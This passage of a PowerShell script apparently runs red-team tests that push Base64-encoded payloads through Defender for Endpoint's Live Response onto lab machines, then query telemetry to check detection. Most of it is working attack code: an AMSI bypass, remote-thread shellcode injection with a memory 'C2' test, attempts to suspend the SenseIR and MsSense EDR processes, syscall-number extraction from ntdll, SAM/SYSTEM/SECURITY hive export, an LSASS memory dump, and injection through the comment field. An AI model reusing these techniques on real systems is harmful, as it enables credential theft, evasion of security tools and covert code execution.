# Command 1
$cmd1 = whoami
Write-Output "CMD1_WHOAMI=$cmd1"

# Command 2 (depends on cmd1)
$cmd2 = hostname
Write-Output "CMD2_HOST=$cmd2"

# Command 3 (depends on cmd2 — get processes on this host)
$cmd3 = Get-Process | Where-Object { $_.WorkingSet -gt 50MB } | Select-Object -First 5 Name,Id,@{N='WS_MB';E={[math]::Round($_.WS/1MB,1)}} | Out-String
Write-Output "CMD3_PROCS=$cmd3"

# Command 4: Test state persistence via file
$stateFile = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\i15e_shell_state.json'
$state = @{ round=1; user=$cmd1; host=$cmd2; timestamp=(Get-Date -f s) } | ConvertTo-Json
$state | Set-Content $stateFile -Force
Write-Output "STATE_SAVED=$stateFile"

# Command 5: Read back and verify
$readBack = Get-Content $stateFile | ConvertFrom-Json
Write-Output "STATE_VERIFY: user=$($readBack.user) host=$($readBack.host) round=$($readBack.round)"
Write-Output "INTERACTIVE_ROUND_COMPLETE"
'@
Run-Test -testName 'P4_A_SHELL_ROUND1' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p4a_code)
Start-Sleep -Seconds 15

# P4_B: Second round — reads state from round 1
$p4b_code = @'
Write-Output "=== SHELL_ROUND2 ==="
$stateFile = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\i15e_shell_state.json'
if (Test-Path $stateFile) {
    $prev = Get-Content $stateFile | ConvertFrom-Json
    Write-Output "PREV_STATE: round=$($prev.round) user=$($prev.user) host=$($prev.host) time=$($prev.timestamp)"
    # Update state for round 2
    $state = @{ round=2; user=$prev.user; host=$prev.host; timestamp=(Get-Date -f s); prev_time=$prev.timestamp } | ConvertTo-Json
    $state | Set-Content $stateFile -Force
    Write-Output "ROUND2: state updated, user=$($prev.user) still active"
    Write-Output "*** CROSS-SESSION INTERACTIVE SHELL CONFIRMED ***"
} else {
    Write-Output "NO_PREVIOUS_STATE: fresh session"
}

# Clean up
Remove-Item $stateFile -Force -ErrorAction SilentlyContinue
Write-Output "CLEANUP: state file removed"
'@
Run-Test -testName 'P4_B_SHELL_ROUND2' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p4b_code)
Start-Sleep -Seconds 15

# P4_C: Args-only interactive (same test but via argsforbidden — no B64 needed)
Run-Test -testName 'P4_C_ARGS_SHELL' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '$user=whoami; $host2=hostname; $procs=(Get-Process | Measure-Object).Count; Write-Output "ARGS_SHELL: user=$user host=$host2 procs=$procs PID=$PID"'
Start-Sleep -Seconds 15

# ============================================================
# PHASE 5: INJECTION CHAIN (3 tests)
# Fresh inject + cross-session verify + SenseIR access
# ============================================================
Write-Output "`n=== PHASE 5: INJECTION CHAIN ==="

# P5_A: Fresh CRT injection into new target
$p5a_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== FRESH_INJECT_I15E ==="

$code = @"
using System;
using System.Runtime.InteropServices;
public class I15E5 {
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int w);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int r);
    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr f, IntPtr p, uint c, ref int t);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] public static extern bool GetExitCodeThread(IntPtr h, ref uint c);
    [DllImport("kernel32.dll")] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $code -Language CSharp

# Find target: prefer RuntimeBroker or explorer
$targets = @('RuntimeBroker','explorer','SearchIndexer','spoolsv')
$target = $null
foreach ($tn in $targets) {
    $p = Get-Process -Name $tn -ErrorAction SilentlyContinue | Select-Object -First 1
    if ($p) { $target = $p; break }
}
if (-not $target) { Write-Output "NO_TARGET"; return }

Write-Output "TARGET: $($target.ProcessName) PID=$($target.Id) WS=$([math]::Round($target.WS/1MB,1))MB"

$hProc = [I15E5]::OpenProcess(0x1F0FFF, $false, $target.Id)
Write-Output "HANDLE: $hProc"

$allocAddr = [I15E5]::VirtualAllocEx($hProc, [IntPtr]::Zero, 4096, 0x3000, 0x40)
Write-Output "ALLOC: $($allocAddr.ToInt64())"

# Beacon: marker + timestamp + shellcode offset + shellcode
$marker = [System.Text.Encoding]::ASCII.GetBytes("I15EMRKR")
$ts = [System.Text.Encoding]::ASCII.GetBytes((Get-Date -Format 'yyyyMMddHHmmss').PadRight(14, [char]0))
$pad = New-Object byte[] 2
$scOffset = [BitConverter]::GetBytes([int]30)
$shellcode = [byte[]]@(0xB8, 0xEF, 0xBE, 0xAD, 0xDE, 0xC3)  # mov eax, 0xDEADBEEF; ret
$scPad = New-Object byte[] (256 - 8 - 14 - 2 - 4 - 6)
$beacon = $marker + $ts + $pad + $scOffset + $shellcode + $scPad

$bw = 0
$writeOk = [I15E5]::WriteProcessMemory($hProc, $allocAddr, $beacon, $beacon.Length, [ref]$bw)
Write-Output "WRITE: ok=$writeOk bytes=$bw"

# Verify
[byte[]]$verify = New-Object byte[] 40
$br = 0
$readOk = [I15E5]::ReadProcessMemory($hProc, $allocAddr, $verify, 40, [ref]$br)
$markerStr = [System.Text.Encoding]::ASCII.GetString($verify, 0, 8)
$scHex = ($verify[30..35] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
Write-Output "VERIFY: marker=$markerStr sc=$scHex"

# CRT
$scAddr = [IntPtr]::Add($allocAddr, 30)
$tid = 0
$hThread = [I15E5]::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $scAddr, [IntPtr]::Zero, 0, [ref]$tid)
Write-Output "CRT: thread=$hThread tid=$tid"
[I15E5]::WaitForSingleObject($hThread, 5000)
$exitCode = [uint32]0
[I15E5]::GetExitCodeThread($hThread, [ref]$exitCode)
Write-Output "EXIT: 0x$($exitCode.ToString('X8'))"

# Store for cross-session
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$json = @{ marker='I15EMRKR'; target=$target.ProcessName; pid=$target.Id; address=$allocAddr.ToInt64(); timestamp=(Get-Date -f s); exit="0x$($exitCode.ToString('X8'))" } | ConvertTo-Json
$json | Set-Content "$outDir\i15e_inject.json" -Force
Write-Output "STORED: i15e_inject.json"

# Bidirectional C2 test
$cmdStr = "CMD:I15E_$(Get-Date -Format 'HHmmss')"
[byte[]]$cmdBytes = [System.Text.Encoding]::ASCII.GetBytes($cmdStr)
$bw2 = 0
[I15E5]::WriteProcessMemory($hProc, [IntPtr]::Add($allocAddr, 40), $cmdBytes, $cmdBytes.Length, [ref]$bw2)
[byte[]]$readBack = New-Object byte[] $cmdBytes.Length
$br2 = 0
[I15E5]::ReadProcessMemory($hProc, [IntPtr]::Add($allocAddr, 40), $readBack, $readBack.Length, [ref]$br2)
$readStr = [System.Text.Encoding]::ASCII.GetString($readBack)
Write-Output "C2_WRITE: '$cmdStr' -> READ_BACK: '$readStr' MATCH=$($cmdStr -eq $readStr)"

[I15E5]::CloseHandle($hThread)
[I15E5]::CloseHandle($hProc)
'@
Run-Test -testName 'P5_A_INJECT' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p5a_code) -timeoutSec 240
Start-Sleep -Seconds 15

# P5_B: SenseIR/MsSense access test
$p5b_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== SENSEIR_ACCESS ==="

$code = @"
using System;
using System.Runtime.InteropServices;
public class I15E5B {
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
    [DllImport("ntdll.dll")] public static extern int NtSuspendProcess(IntPtr h);
    [DllImport("ntdll.dll")] public static extern int NtResumeProcess(IntPtr h);
}
"@
Add-Type -TypeDefinition $code -Language CSharp

# Test access to SenseIR
$senseIR = Get-Process -Name SenseIR -ErrorAction SilentlyContinue | Select-Object -First 1
if ($senseIR) {
    Write-Output "SENSEIR: PID=$($senseIR.Id)"
    # Try various access rights
    foreach ($rights in @(0x0400, 0x0800, 0x1F0FFF)) {
        $h = [I15E5B]::OpenProcess($rights, $false, $senseIR.Id)
        $label = switch ($rights) { 0x0400 {'QUERY_INFO'}; 0x0800 {'SUSPEND_RESUME'}; 0x1F0FFF {'ALL_ACCESS'} }
        Write-Output "  $label (0x$($rights.ToString('X'))): handle=$h"
        if ($h -ne [IntPtr]::Zero) { [I15E5B]::CloseHandle($h) }
    }

    # Try suspend + immediate resume (non-destructive)
    $hSR = [I15E5B]::OpenProcess(0x0800, $false, $senseIR.Id)
    if ($hSR -ne [IntPtr]::Zero) {
        $suspResult = [I15E5B]::NtSuspendProcess($hSR)
        Write-Output "SUSPEND_ATTEMPT: NTSTATUS=0x$($suspResult.ToString('X8'))"
        if ($suspResult -eq 0) {
            Start-Sleep -Milliseconds 500
            $resumeResult = [I15E5B]::NtResumeProcess($hSR)
            Write-Output "RESUME: NTSTATUS=0x$($resumeResult.ToString('X8'))"
            Write-Output "*** SENSEIR SUSPEND/RESUME CONFIRMED ***"
        }
        [I15E5B]::CloseHandle($hSR)
    }
}

# Test access to MsSense
$msSense = Get-Process -Name MsSense -ErrorAction SilentlyContinue | Select-Object -First 1
if ($msSense) {
    Write-Output "`nMSSENSE: PID=$($msSense.Id)"
    foreach ($rights in @(0x0400, 0x0800, 0x1F0FFF)) {
        $h = [I15E5B]::OpenProcess($rights, $false, $msSense.Id)
        $label = switch ($rights) { 0x0400 {'QUERY_INFO'}; 0x0800 {'SUSPEND_RESUME'}; 0x1F0FFF {'ALL_ACCESS'} }
        Write-Output "  $label (0x$($rights.ToString('X'))): handle=$h"
        if ($h -ne [IntPtr]::Zero) {
            if ($rights -eq 0x0800) {
                $suspResult = [I15E5B]::NtSuspendProcess($h)
                Write-Output "  MSSENSE_SUSPEND_ATTEMPT: NTSTATUS=0x$($suspResult.ToString('X8'))"
                if ($suspResult -eq 0) {
                    Start-Sleep -Milliseconds 200
                    [I15E5B]::NtResumeProcess($h)
                    Write-Output "  *** MSSENSE SUSPEND/RESUME POSSIBLE ***"
                }
            }
            [I15E5B]::CloseHandle($h)
        }
    }
}
'@
Run-Test -testName 'P5_B_SENSEIR_ACCESS' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p5b_code) -timeoutSec 240
Start-Sleep -Seconds 15

# P5_C: Cross-session inject verify + SSN extraction
$p5c_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== SSN_EXTRACT + INJECT_VERIFY ==="

# --- SSN Extraction from ntdll ---
Write-Output "--- NTDLL SSN EXTRACTION ---"
$ntdllPath = "$env:SystemRoot\System32\ntdll.dll"
$ntdllBytes = [IO.File]::ReadAllBytes($ntdllPath)
Write-Output "NTDLL_SIZE: $($ntdllBytes.Length)"

# Parse PE
$peOffset = [BitConverter]::ToInt32($ntdllBytes, 0x3C)
$exportRVA = [BitConverter]::ToInt32($ntdllBytes, $peOffset + 0x88)
$exportSize = [BitConverter]::ToInt32($ntdllBytes, $peOffset + 0x8C)
$numSections = [BitConverter]::ToInt16($ntdllBytes, $peOffset + 6)
$optHeaderSize = [BitConverter]::ToInt16($ntdllBytes, $peOffset + 20)
$sectionStart = $peOffset + 24 + $optHeaderSize
Write-Output "PE: offset=0x$($peOffset.ToString('X')) exportRVA=0x$($exportRVA.ToString('X')) sections=$numSections"

# Find .text section for RVA-to-offset
$textOffset = 0; $textRVA = 0; $textSize = 0
for ($i = 0; $i -lt $numSections; $i++) {
    $secOff = $sectionStart + ($i * 40)
    $secName = [System.Text.Encoding]::ASCII.GetString($ntdllBytes, $secOff, 8).Trim([char]0)
    $secVSize = [BitConverter]::ToInt32($ntdllBytes, $secOff + 8)
    $secVAddr = [BitConverter]::ToInt32($ntdllBytes, $secOff + 12)
    $secRawOff = [BitConverter]::ToInt32($ntdllBytes, $secOff + 20)
    if ($secName -eq '.text') { $textOffset = $secRawOff; $textRVA = $secVAddr; $textSize = $secVSize }
}

# Scan for syscall stubs: 4C 8B D1 B8 XX 00 00 00 (mov r10,rcx; mov eax,SSN)
$ssnCount = 0
$ssns = @()
for ($i = $textOffset; $i -lt ($textOffset + $textSize - 8); $i++) {
    if ($ntdllBytes[$i] -eq 0x4C -and $ntdllBytes[$i+1] -eq 0x8B -and $ntdllBytes[$i+2] -eq 0xD1 -and $ntdllBytes[$i+3] -eq 0xB8) {
        $ssn = [BitConverter]::ToInt32($ntdllBytes, $i+4)
        if ($ssn -lt 0x200) {
            $ssnCount++
            if ($ssnCount -le 15) {
                $hex = ($ntdllBytes[($i)..($i+7)] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
                $ssns += "SSN=0x$($ssn.ToString('X4')) OFFSET=0x$($i.ToString('X')) BYTES=$hex"
            }
        }
    }
}
Write-Output "SSN_STUBS_FOUND: $ssnCount"
foreach ($s in $ssns) { Write-Output "  $s" }

# --- Cross-session inject verify ---
Write-Output "`n--- CROSS_SESSION_VERIFY ---"
$outDir = 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$jsonFiles = Get-ChildItem "$outDir\i15*_inject.json" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending
Write-Output "INJECT_FILES: $($jsonFiles.Count)"

$code2 = @"
using System;
using System.Runtime.InteropServices;
public class I15E5C {
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr a, byte[] b, int s, ref int r);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $code2 -Language CSharp

foreach ($jf in $jsonFiles) {
    $data = [IO.File]::ReadAllText($jf.FullName) | ConvertFrom-Json
    Write-Output "  FILE: $($jf.Name) target=$($data.target) pid=$($data.pid) addr=$($data.address)"
    if (-not $data.pid -or -not $data.address) { Write-Output "    SKIP: missing pid/address"; continue }
    $proc = Get-Process -Id $data.pid -ErrorAction SilentlyContinue
    if (-not $proc) { Write-Output "    DEAD: PID $($data.pid) not running"; continue }
    $hProc = [I15E5C]::OpenProcess(0x0010, $false, [int]$data.pid)
    if ($hProc -eq [IntPtr]::Zero) { Write-Output "    OPEN_FAIL"; continue }
    [byte[]]$buf = New-Object byte[] 40
    $br = 0
    $readOk = [I15E5C]::ReadProcessMemory($hProc, [IntPtr]::new([long]$data.address), $buf, 40, [ref]$br)
    $marker = [System.Text.Encoding]::ASCII.GetString($buf, 0, 8)
    $scHex = ($buf[30..35] | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
    Write-Output "    READ: ok=$readOk marker='$marker' sc=$scHex"
    if ($marker -match 'I15[BCDE]MRKR') { Write-Output "    *** BEACON STILL ALIVE ***" }
    [I15E5C]::CloseHandle($hProc)
}
'@
Run-Test -testName 'P5_C_SSN_VERIFY' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p5c_code) -timeoutSec 240
Start-Sleep -Seconds 15

# ============================================================
# PHASE 6: CREDENTIAL CHAIN (2 tests)
# SAM/SYSTEM export + LSASS MiniDump (ws2 only, PPL=0x00)
# ============================================================
Write-Output "`n=== PHASE 6: CREDENTIAL CHAIN ==="

$p6a_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== CREDENTIAL_CHAIN ==="

# SAM/SYSTEM/SECURITY export
$outDir = "C:\Temp"
if (-not (Test-Path $outDir)) { New-Item -Path $outDir -ItemType Directory -Force | Out-Null }

$hives = @('SAM','SYSTEM','SECURITY')
foreach ($hive in $hives) {
    $path = "$outDir\i15e_$hive"
    Remove-Item $path -Force -ErrorAction SilentlyContinue
    $result = & reg.exe save "HKLM\$hive" $path /y 2>&1
    if (Test-Path $path) {
        $size = (Get-Item $path).Length
        $header = [IO.File]::ReadAllBytes($path) | Select-Object -First 4
        $magic = [System.Text.Encoding]::ASCII.GetString($header)
        Write-Output "$hive`: SIZE=$size MAGIC=$magic $(if($magic -eq 'regf'){'VALID'}else{'INVALID'})"
    } else {
        Write-Output "$hive`: FAILED ($result)"
    }
}

# Boot key extraction
Write-Output "`n--- BOOT KEY ---"
$parts = @('JD','Skew1','GBG','Data')
foreach ($part in $parts) {
    try {
        $key = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$part" -ErrorAction Stop
        $class = (Get-Item "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$part").GetValue('')
        Write-Output "  $part`: CLASS_LEN=$(if($class){$class.Length}else{0})"
    } catch { Write-Output "  $part`: ERR=$_" }
}

# LSASS MiniDump
Write-Output "`n--- LSASS MINIDUMP ---"
$code = @"
using System;
using System.Runtime.InteropServices;
public class I15E6 {
    [DllImport("dbghelp.dll", SetLastError=true)]
    public static extern bool MiniDumpWriteDump(IntPtr hProcess, uint processId, IntPtr hFile, uint dumpType, IntPtr exParam, IntPtr userStream, IntPtr callbackParam);
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $code -Language CSharp

$lsass = Get-Process -Name lsass -ErrorAction SilentlyContinue
if ($lsass) {
    Write-Output "LSASS: PID=$($lsass.Id) WS=$([math]::Round($lsass.WS/1MB,1))MB"
    $hLsass = [I15E6]::OpenProcess(0x1F0FFF, $false, $lsass.Id)
    Write-Output "HANDLE: $hLsass"
    if ($hLsass -ne [IntPtr]::Zero) {
        $dumpPath = "$outDir\i15e_lsass.dmp"
        Remove-Item $dumpPath -Force -ErrorAction SilentlyContinue
        $fs = [IO.File]::Create($dumpPath)
        $sw = [System.Diagnostics.Stopwatch]::StartNew()
        $dumpOk = [I15E6]::MiniDumpWriteDump($hLsass, [uint32]$lsass.Id, $fs.SafeFileHandle.DangerousGetHandle(), 2, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)
        $sw.Stop()
        $fs.Close()
        $dumpSize = (Get-Item $dumpPath).Length
        $dumpHeader = [IO.File]::ReadAllBytes($dumpPath) | Select-Object -First 4
        $dumpMagic = [System.Text.Encoding]::ASCII.GetString($dumpHeader)
        Write-Output "DUMP: ok=$dumpOk size=$([math]::Round($dumpSize/1MB,1))MB magic=$dumpMagic time=$($sw.ElapsedMilliseconds)ms"
        $hexFirst32 = ([IO.File]::ReadAllBytes($dumpPath) | Select-Object -First 32 | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        Write-Output "FIRST_32: $hexFirst32"
        # Cleanup
        Remove-Item $dumpPath -Force -ErrorAction SilentlyContinue
        Write-Output "CLEANUP: dump deleted"
        [I15E6]::CloseHandle($hLsass)
    } else { Write-Output "OPEN_FAILED: PPL may block" }
} else { Write-Output "LSASS: NOT_FOUND" }

# Cleanup hive files
foreach ($hive in $hives) { Remove-Item "$outDir\i15e_$hive" -Force -ErrorAction SilentlyContinue }
Write-Output "CLEANUP: hive files deleted"
'@
Run-Test -testName 'P6_A_CRED_CHAIN' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p6a_code) -timeoutSec 300
Start-Sleep -Seconds 15

# P6_B: ws4 credential test (Win11 PPL=0x41 should block LSASS)
$p6b_code = @'
$ErrorActionPreference = 'Continue'
Write-Output "=== WS4_CRED_TEST ==="

# SAM export (should work regardless of PPL)
$outDir = "C:\Temp"
if (-not (Test-Path $outDir)) { New-Item -Path $outDir -ItemType Directory -Force | Out-Null }
$result = & reg.exe save "HKLM\SAM" "$outDir\i15e_SAM" /y 2>&1
if (Test-Path "$outDir\i15e_SAM") {
    $size = (Get-Item "$outDir\i15e_SAM").Length
    Write-Output "SAM: SIZE=$size EXPORTED=YES"
    Remove-Item "$outDir\i15e_SAM" -Force
} else { Write-Output "SAM: FAILED=$result" }

# LSASS access test
$lsass = Get-Process -Name lsass -ErrorAction SilentlyContinue
if ($lsass) {
    Write-Output "LSASS: PID=$($lsass.Id) WS=$([math]::Round($lsass.WS/1MB,1))MB"
    # Check PPL
    try {
        $protInfo = (Get-Process -Id $lsass.Id).Handle
        Write-Output "LSASS_HANDLE: $protInfo (if non-zero, we have access despite PPL)"
    } catch { Write-Output "LSASS_HANDLE: BLOCKED=$_" }
}

Write-Output "OS: $((Get-WmiObject Win32_OperatingSystem).Caption)"
Write-Output "PPL_NOTE: Win11 LSASS PPL=0x41 should block full access"
'@
Run-Test -testName 'P6_B_WS4_CREDS' -machineId $ws4 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p6b_code) -timeoutSec 180
Start-Sleep -Seconds 15

# ============================================================
# PHASE 7: WRAPPER FORENSICS + COMMENT INJECTION
# ============================================================
Write-Output "`n=== PHASE 7: WRAPPER + COMMENT ==="

# P7_A: Deep wrapper analysis
$p7a_code = @'
Write-Output "=== WRAPPER_DEEP_ANALYSIS ==="
Write-Output "PID: $PID"
Write-Output "PARENT: $((Get-Process -Id $PID).Parent.Id) ($((Get-Process -Id $PID).Parent.ProcessName))"
Write-Output "CMDLINE: $([Environment]::CommandLine)"
Write-Output "EXEC_POLICY: $(Get-ExecutionPolicy)"
Write-Output "LANGUAGE: $($ExecutionContext.SessionState.LanguageMode)"
Write-Output "PSVERSIONTABLE: $($PSVersionTable.PSVersion)"

# Check for SenseIR wrapper files
$wrapperDirs = @(
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp',
    'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection'
)
foreach ($dir in $wrapperDirs) {
    $scripts = Get-ChildItem "$dir\*.ps1" -ErrorAction SilentlyContinue
    foreach ($s in $scripts) {
        Write-Output "WRAPPER_SCRIPT: $($s.FullName) SIZE=$($s.Length)"
        $first5 = Get-Content $s.FullName -First 5 -ErrorAction SilentlyContinue
        foreach ($line in $first5) { Write-Output "  | $line" }
    }
}

# Transcript info
$transcripts = Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\PSScript_Transcript_*' -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 3
foreach ($t in $transcripts) {
    Write-Output "`nTRANSCRIPT: $($t.Name) SIZE=$($t.Length)"
    $header = Get-Content $t.FullName -First 15
    foreach ($line in $header) { Write-Output "  $line" }
}

# Module path and loaded assemblies
Write-Output "`nMODULE_PATH: $env:PSModulePath"
Write-Output "LOADED_ASSEMBLIES: $([AppDomain]::CurrentDomain.GetAssemblies().Count)"
'@
Run-Test -testName 'P7_A_WRAPPER_DEEP' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p7a_code) -timeoutSec 120
Start-Sleep -Seconds 15

# P7_B: Comment field with PS code injection
$psComment = 'test$(Write-Output INJECTED)'
$cmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_argsforbidden.ps1' }, @{ key = 'Args'; value = 'Write-Output "COMMENT_INJECT_TEST:OK"' }) }
Run-Test-Raw -testName 'P7_B_COMMENT_INJECT' -machineId $ws2 -commands @($cmd) -comment $psComment
Start-Sleep -Seconds 15

# P7_C: Comment with B64 payload
$b64Comment = "B64_$(Encode-B64 'whoami')"
$cmd2 = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_argsforbidden.ps1' }, @{ key = 'Args'; value = 'Write-Output "B64_COMMENT_TEST:OK"' }) }
Run-Test-Raw -testName 'P7_C_B64_COMMENT' -machineId $ws2 -commands @($cmd2) -comment $b64Comment
Start-Sleep -Seconds 15

# ============================================================
# PHASE 8: CROSS-MACHINE EXECUTION (ws4 + fs1)
# Same methods on different OSes
# ============================================================
Write-Output "`n=== PHASE 8: CROSS-MACHINE ==="

# P8_A: ws4 Args injection (Win11)
Run-Test -testName 'P8_A_WS4_ARGS' -machineId $ws4 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '$h=@{}; $h[''x'']=''WS4_WIN11''; Write-Output "ARGS:$($h.x) $(whoami) $(hostname)"'
Start-Sleep -Seconds 15

# P8_B: fs1 Args injection (Server2022)
Run-Test -testName 'P8_B_FS1_ARGS' -machineId $fs1 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '$h=@{}; $h[''x'']=''FS1_SERVER''; Write-Output "ARGS:$($h.x) $(whoami) $(hostname)"'
Start-Sleep -Seconds 15

# P8_C: ws4 full exec method matrix (via B64, 8 methods)
$p8c_code = @'
Write-Output "=== WS4_METHOD_MATRIX ==="
$r = @()
$r += "M1=$(whoami)"
$r += "M2=$([ScriptBlock]::Create('hostname').Invoke())"
$r += "M3=$(IEX '"M3_OK"')"
$r += "M4=$(& cmd.exe /c 'echo M4_%COMPUTERNAME%')"
$r += "M5=$(& powershell.exe -NoP -C 'Write-Output M5_OK')"
try { $psi = New-Object System.Diagnostics.ProcessStartInfo; $psi.FileName='cmd.exe'; $psi.Arguments='/c echo M6_OK'; $psi.UseShellExecute=$false; $psi.RedirectStandardOutput=$true; $psi.CreateNoWindow=$true; $p = [System.Diagnostics.Process]::Start($psi); $r += "M6=$($p.StandardOutput.ReadToEnd().Trim())"; $p.WaitForExit() } catch { $r += "M6=ERR" }
try { $ws = New-Object -COM WScript.Shell; $ex = $ws.Exec('cmd /c echo M13_OK'); do { Start-Sleep -ms 100 } while ($ex.Status -eq 0); $r += "M13=$($ex.StdOut.ReadAll().Trim())" } catch { $r += "M13=ERR" }
foreach ($x in $r) { Write-Output $x }
Write-Output "WS4_METHODS=$($r.Count)"
'@
Run-Test -testName 'P8_C_WS4_METHODS' -machineId $ws4 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p8c_code) -timeoutSec 180
Start-Sleep -Seconds 15

# P8_D: fs1 full exec method matrix
$p8d_code = @'
Write-Output "=== FS1_METHOD_MATRIX ==="
$r = @()
$r += "M1=$(whoami)"
$r += "M2=$([ScriptBlock]::Create('hostname').Invoke())"
$r += "M3=$(IEX '"M3_OK"')"
$r += "M4=$(& cmd.exe /c 'echo M4_%COMPUTERNAME%')"
$r += "M5=$(& powershell.exe -NoP -C 'Write-Output M5_OK')"
$r += "DOMAIN=$env:USERDOMAIN"
$r += "DNSDOMAIN=$((Get-WmiObject Win32_ComputerSystem).Domain)"
foreach ($x in $r) { Write-Output $x }
Write-Output "FS1_METHODS=$($r.Count)"
'@
Run-Test -testName 'P8_D_FS1_METHODS' -machineId $fs1 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p8d_code) -timeoutSec 180
Start-Sleep -Seconds 15

# ============================================================
# PHASE 9: AH AUDIT (6 queries)
# ============================================================
Write-Output "`n=== PHASE 9: AH AUDIT ==="

Run-AH -testName 'P9_A_PROCESS_TREE' -kql @"
DeviceProcessEvents
| where Timestamp > ago(2h)
| where InitiatingProcessFileName =~ "SenseIR.exe"
| summarize count() by DeviceName, FileName, ProcessCommandLine
| order by count_ desc
| take 20
"@

Run-AH -testName 'P9_B_CHILD_PROCS' -kql @"
DeviceProcessEvents
| where Timestamp > ago(2h)
| where InitiatingProcessFileName == "powershell.exe"
| where FileName in ("cmd.exe","powershell.exe","schtasks.exe","sc.exe","reg.exe")
| summarize count() by DeviceName, FileName
| order by count_ desc
"@

Run-AH -testName 'P9_C_FILE_ACTIVITY' -kql @"
DeviceFileEvents
| where Timestamp > ago(2h)
| where InitiatingProcessFileName in ("powershell.exe","cmd.exe")
| where FolderPath !contains "PSScriptOutputs"
| summarize count() by DeviceName, ActionType, FileName
| order by count_ desc
| take 20
"@

Run-AH -testName 'P9_D_REGISTRY' -kql @"
DeviceRegistryEvents
| where Timestamp > ago(2h)
| where InitiatingProcessFileName == "powershell.exe"
| where RegistryKey contains "I15E" or RegistryKey contains "SAM" or RegistryKey contains "SECURITY"
| summarize count() by DeviceName, ActionType, RegistryKey
| order by count_ desc
"@

Run-AH -testName 'P9_E_ALERTS' -kql @"
DeviceAlertEvents
| where Timestamp > ago(2h)
| project Timestamp, DeviceName, Title, Category, Severity
| order by Timestamp desc
| take 20
"@

Run-AH -testName 'P9_F_INJECTION_EVENTS' -kql @"
DeviceEvents
| where Timestamp > ago(2h)
| where ActionType in ("CreateRemoteThreadApiCall","NtAllocateVirtualMemoryApiCall","NtAllocateVirtualMemoryRemoteApiCall","QueueUserApcRemoteApiCall")
| summarize count() by DeviceName, ActionType
| order by count_ desc
"@

# ============================================================
# RESULTS SUMMARY
# ============================================================
Write-Output "`n`n========================================"
